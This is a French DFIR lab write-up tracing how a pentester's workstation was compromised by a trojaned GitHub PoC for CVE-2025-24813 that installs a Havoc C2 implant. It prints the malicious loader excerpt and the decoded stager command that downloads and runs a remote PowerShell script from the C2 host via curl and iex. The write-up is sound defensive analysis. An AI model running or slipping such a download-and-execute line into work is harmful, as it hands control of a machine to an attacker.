---
layout: single
header:
  overlay_image: /assets/images/banner-025.jpg
  overlay_filter: 0.6
toc: true
toc_depth: 6
toc_label: Table of Contents
title: "Investigation SOC : un faux PoC GitHub (CVE-2025-24813) compromet le pentester — implant C2 Havoc"
date: 2026-12-09
categories: [SOC, DFIR]
tags: [dfir, soc, cve-2025-24813, apache-tomcat, havoc, c2, powershell, supply-chain, github, malicious-poc, base64, protonea, chocolatey, windows, mitre-attck]
---

**Analyste :** Berrahal Mohammed  
**Environnement :** Workstation Windows (`10.8.0.100`), Serveur interne (`10.8.0.101` / `176.16.45.117`)  

---

## Résumé

Un pentester a téléchargé depuis GitHub un faux PoC pour **CVE-2025-24813** (Apache Tomcat RCE) en préparant une mission contre la société *AegisTech*. Le script contenait une charge cachée encodée en base64, exécutée automatiquement au lancement, qui a déployé un implant du framework **Havoc C2** sur sa propre machine — le chasseur est devenu la cible avant même d'attaquer sa cible réelle.

| IOC | Valeur |
|---|---|
| Domaine C2 | `protonea.com` |
| IP C2 | `176.16.45.117` (= `10.8.0.101` côté interne) |
| Port stage | `8000` (`/script.ps1`) |
| Port teamserver Havoc | `40056` |
| Framework C2 | **Havoc** |
| Fichier piégé | `CVE-2025-24813-PoC.py` (ajouté le 09/07/2025, après les rapports du pentester) |

---

## 1. Contexte et topologie

Le lab met à disposition une workstation Windows (RDP, `10.8.0.100`) utilisée par un pentester, ainsi qu'un serveur interne (`10.8.0.101`, visible aussi en externe sous `176.16.45.117` via le nom `protonea.com`). L'objectif est de reconstituer, à partir d'artefacts laissés sur la workstation, une chaîne d'attaque dans laquelle le pentester lui-même a été compromis par un outil piégé.

**Topologie fournie par le lab :**

```
VPN (10.0.0.1)
   │
   ├── IT Perimeter
        ├── Workstation (Windows) 10.8.0.100
        └── Unknown Server (Linux)   10.8.0.101 / 176.16.45.117
```

---

## Q1  — Hostname de la machine du pentester
> What is the hostname of the pentester's machine?

```powershell
hostname
```

**Sortie :**

```
EC2AMAZ-P3GGCP9
```

**Vérification :**

```powershell
ipconfig
# → IPv4 Address (Local Area Connection) : 10.8.0.100
```

> La carte réseau portant l'IP `10.8.0.100` (celle de la workstation donnée par l'énoncé) confirme qu'on est sur la bonne machine.

**✅ Réponse validée :** `EC2AMAZ-P3GGCP9`

---

## Q2  — Outils de pentest installés (gestionnaire de paquets)
> Which of the following pentesting tools are installed on the machine, according to the package manager?

```powershell
choco list
```

**Sortie (extrait pertinent) :**

```
burp-suite-free-edition 2022.12.4
hashcat 6.2.6
nmap 7.98.0
(pas d'entrée "john" ou "johntheripper")
```

> Chocolatey est le gestionnaire de paquets présent sur cette machine Windows. Trois des quatre propositions apparaissent dans la liste installée ; John the Ripper n'y figure pas.

**✅ Réponse validée :** Burp Suite, Nmap, Hashcat

---

## Q3  — Dernière entreprise auditée par le pentester
> What is the name of the company the pentester last conducted a pentest for?

```powershell
dir C:\Users\Administrator\Desktop, C:\Users\Administrator\Documents, C:\Users\Administrator\Downloads
```

**Sortie :**

```
Desktop\Pentest Reports   (dossier, LastWriteTime 9/4/2025 9:41 PM)
Desktop\Tools             (dossier, LastWriteTime 9/7/2025 8:51 PM)
```

```powershell
dir "C:\Users\Administrator\Desktop\Pentest Reports" -Recurse
```

**Sortie :**

```
Report_AegisTech.pdf    9/4/2025 9:35 PM
Report_BlueWave.pdf     9/4/2025 9:35 PM
Report_Novacore.pdf     9/4/2025 9:35 PM
```

> Les trois rapports ont la même date de copie sur disque : il faut lire la date réelle du test **à l'intérieur** de chaque PDF (page de garde / section Approach).

**Analyse du contenu des 3 rapports :**

| Rapport | Type | Période du test | Page de garde |
|---|---|---|---|
| `Report_BlueWave.pdf` | Android Pentest | 15–18 juin 2025 | 21 juin 2025 |
| `Report_Novacore.pdf` | AD Pentest | 1–4 juillet 2025 | 5 juillet 2025 |
| **`Report_AegisTech.pdf`** | **Network Pentest** | **6–10 août 2025** | **11 août 2025** |

> AegisTech est daté le plus récemment des trois — c'est donc le dernier pentest effectué.

**✅ Réponse validée :** AegisTech

---

## Q4  — Événement malveillant principal
> What was the primary malicious event that occurred on the pentester's machine?

### Pistes explorées et écartées

| Piste | Verdict |
|---|---|
| Dossier `Tools` | Seul `CVE-2025-24813-PoC-main` est ajouté après coup (9/7/2025) ; les autres outils datent du déploiement initial (9/4/2025) |
| `Documents\WindowsPowerShell\test.ps1` | Script anodin (`PasswordNeverExpires` sur comptes locaux) — pas malveillant |
| `openvpn-connect-3.5.1.3946_signed.msi` | Signature Authenticode **Valid** — logiciel légitime d'accès au lab |

### Découverte clé — lecture du PoC

```powershell
type "C:\Users\Administrator\Desktop\Tools\CVE-2025-24813-PoC-main\CVE-2025-24813-PoC-main\CVE-2025-24813-PoC.py"
```

**Extrait critique du script :**

```python
def generate_decoded_payload():
    encoded  = "U2V0LUV4ZWN1dGlvblBvbGljeSBCeXBhc3MgLVNjb3BlIFByb2Nlc3Mg..."
    encoded1 = "cG93ZXJzaGVsbAo="
    ...
    subprocess.run([decoded1_str, "-Command", decoded_str], check=True)
```

> Cette fonction est appelée automatiquement au lancement du script, **avant même l'exploitation du CVE lui-même**. Elle décode deux chaînes base64 et exécute une commande PowerShell via `subprocess.run` — un comportement totalement étranger à un PoC légitime pour CVE-2025-24813.

### Vérification — Defender / Prefetch

```powershell
Get-MpThreatDetection | Select InitialDetectionTime, ThreatID, Resources
# → (vide)

dir C:\Windows\Prefetch | Sort LastWriteTime -Descending
# → (vide)
```

> L'absence de détection et de traces Prefetch s'explique par l'exécution **en mémoire** (`Invoke-Expression`), sans écriture sur disque.

**✅ Réponse validée :** A malicious file was executed

---

## Q5 — Commande PowerShell cachée dans le base64
> What is the full PowerShell command hidden inside the base64 encoded string in the malicious Python script?

```powershell
[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("U2V0LUV4ZWN1dGlvblBvbGljeSBCeXBhc3MgLVNjb3BlIFByb2Nlc3MgLUZvcmNlOyBjdXJsIGh0dHA6Ly9wcm90b25lYS5jb206ODAwMC9zY3JpcHQucHMxIHwgaWV4Cg=="))
```

**Sortie décodée :**

```
Set-ExecutionPolicy Bypass -Scope Process -Force; curl http://protonea.com:8000/script.ps1 | iex
```

**Décomposition de la commande :**

| Segment | Rôle |
|---|---|
| `Set-ExecutionPolicy Bypass -Scope Process -Force` | Désactive la politique d'exécution PowerShell pour le processus courant |
| `curl http://protonea.com:8000/script.ps1` | Télécharge un script distant depuis le C2 |
| `\| iex` | Exécute le script directement en mémoire (`Invoke-Expression`) |

> **Remarque opérationnelle :** une tentative d'exécution réelle de cette commande a échoué (*"Unable to connect to the remote server"*), le service distant n'étant pas joignable au moment du test. La réponse attendue reste la commande décodée elle-même, indépendamment de son exécutabilité au moment du test.

**✅ Réponse validée :**
```
Set-ExecutionPolicy Bypass -Scope Process -Force; curl http://protonea.com:8000/script.ps1 | iex
```

---

## Q6  — Hostname du serveur C2
> What is the hostname of the C2 server controlling the pentester's machine?

```powershell
Resolve-DnsName protonea.com
```

**Sortie :**

```
Name            Type  TTL    IPAddress
protonea.com    A     60395  176.16.45.117
```

```powershell
Get-Content C:\Windows\System32\drivers\etc\hosts
```

**Sortie (extrait) :**

```
176.16.45.117    protonea.com
```

> Une entrée a été ajoutée manuellement dans le fichier `hosts` local, forçant la résolution de `protonea.com` vers `176.16.45.117` — l'IP du serveur du lab, déjà identifiée sur le réseau `176.16.0.0/16`.

**Confirmation par résolution inverse :**

```powershell
Resolve-DnsName 176.16.45.117 -Type PTR
```

**Sortie :**

```
Name                         Type  NameHost
117.45.16.176.in-addr.arpa.  PTR   protonea.com
```

> `ping -a` et l'enregistrement PTR confirment tous deux le même nom ; `nslookup` seul a échoué car il interrogeait un autre résolveur DNS (`176.16.0.2`).

**✅ Réponse validée :** `protonea.com`

---

## Q7  — Framework C2 utilisé
> Which Command and Control (C2) Framework are the malicious actors using?

```powershell
Get-NetTCPConnection -RemoteAddress 176.16.45.117
```

**Sortie :**

```
No MSFT_NetTCPConnection objects found
```

> Aucune connexion active au C2 au moment du test.

**Scan de services sur le C2 :**

```bash
nmap -Pn -sV -p 22,80,443,3000,7443,8000,8443,8888,31337,40056,50050 176.16.45.117
```

**Sortie (extrait) :**

```
22/tcp    open   ssh      OpenSSH 8.9p1 Ubuntu 3ubuntu0.13
443/tcp   open   ssl/http nginx                (en-tête X-Havoc: true)
40056/tcp open   ssl/http Golang net/http server
(tous les autres ports de la liste : closed)
```

**Analyse :**

| Indice | Signification |
|---|---|
| Port `40056` ouvert | Port par défaut du **teamserver Havoc** |
| Service Go (`net/http`) | Signature technique du teamserver Havoc, avec redirection 301 vers `/home/` |
| Header `X-Havoc: true` sur le port 443 (nginx) | **Confirmation explicite** du framework |
| Ports `31337`/`8888` (Sliver), `50050` (Cobalt Strike), `7443` (Covenant) | Tous fermés — aucun service Go/.NET/Java correspondant |

**✅ Réponse validée :** Havoc

---

## 2. Chronologie et liens entre les réponses

Les sept réponses obtenues s'enchaînent en une seule chaîne d'attaque cohérente :

```
Étape 1 — Identification de l'environnement (Q1)
  EC2AMAZ-P3GGCP9 (10.8.0.100) confirmée comme workstation du pentester
       ↓
Étape 2 — Inventaire de l'outillage légitime (Q2)
  Burp, nmap, hashcat → machine équipée pour auditer, pas a priori pour être compromise
       ↓
Étape 3 — Contexte métier du pentester (Q3)
  BlueWave → Novacore → AegisTech : routine de missions successives
       ↓
Étape 4 — Le vecteur de compromission (Q4)
  PoC CVE-2025-24813 téléchargé pour la mission AegisTech (ajouté après les rapports)
  → charge cachée exécutée au lancement : le chasseur devient la cible
       ↓
Étape 5 — Le mécanisme technique exact (Q5)
  base64 → PowerShell → téléchargement + exécution en mémoire (iex) depuis protonea.com:8000
  → stage loader classique d'un implant C2
       ↓
Étape 6 — Identification du C2 (Q6)
  Entrée hosts falsifiée → protonea.com résout vers 176.16.45.117 (= 10.8.0.101 interne)
       ↓
Étape 7 — Identification du framework C2 (Q7)
  Port 40056 + header X-Havoc: true → framework Havoc confirmé
```

### Synthèse

La chaîne complète reconstituée : un attaquant a publié sur GitHub un **faux PoC** pour CVE-2025-24813, en apparence fonctionnel, mais contenant une commande cachée qui installe un implant du framework **Havoc** sur la machine de quiconque l'exécute. Le pentester, en préparant sa mission contre AegisTech, a téléchargé et exécuté ce PoC sur sa propre workstation, se faisant lui-même compromettre par le C2 hébergé sur `protonea.com` (`176.16.45.117` / `10.8.0.101`), **avant même d'attaquer sa cible réelle**.

---

## 3. Indicateurs de compromission (IOC)

| Type | Valeur |
|---|---|
| Domaine C2 | `protonea.com` |
| IP C2 | `176.16.45.117` (= `10.8.0.101` côté interne) |
| Port C2 (stage) | `8000` (`/script.ps1`) |
| Port C2 (teamserver Havoc) | `40056` |
| Framework C2 | Havoc |
| Fichier piégé | `CVE-2025-24813-PoC.py` (ajouté le 09/07/2025, après les rapports du pentester) |
| Mécanisme | Charge base64 dans un script Python, exécutée via `subprocess.run` + PowerShell `iex` |
| Entrée `hosts` forcée | `176.16.45.117  protonea.com` |

---

## Leçons clés

- **Supply-chain / PoC piégés :** un outil téléchargé depuis GitHub pour exploiter un CVE peut lui-même être l'arme — toujours lire le code source avant exécution, même (surtout) sous pression de deadline de mission
- **Exécution en mémoire = pas de trace Prefetch/Defender :** `Invoke-Expression` depuis un flux réseau laisse très peu d'artefacts disque
- **Le fichier `hosts` comme vecteur de camouflage C2 :** une entrée statique permet de faire résoudre un nom de domaine arbitraire vers l'infrastructure de l'attaquant sans dépendre du DNS public
- **Fingerprinting de framework C2 par port/en-tête :** `X-Havoc: true` et le port 40056 suffisent à attribuer un C2 sans accès au teamserver lui-même
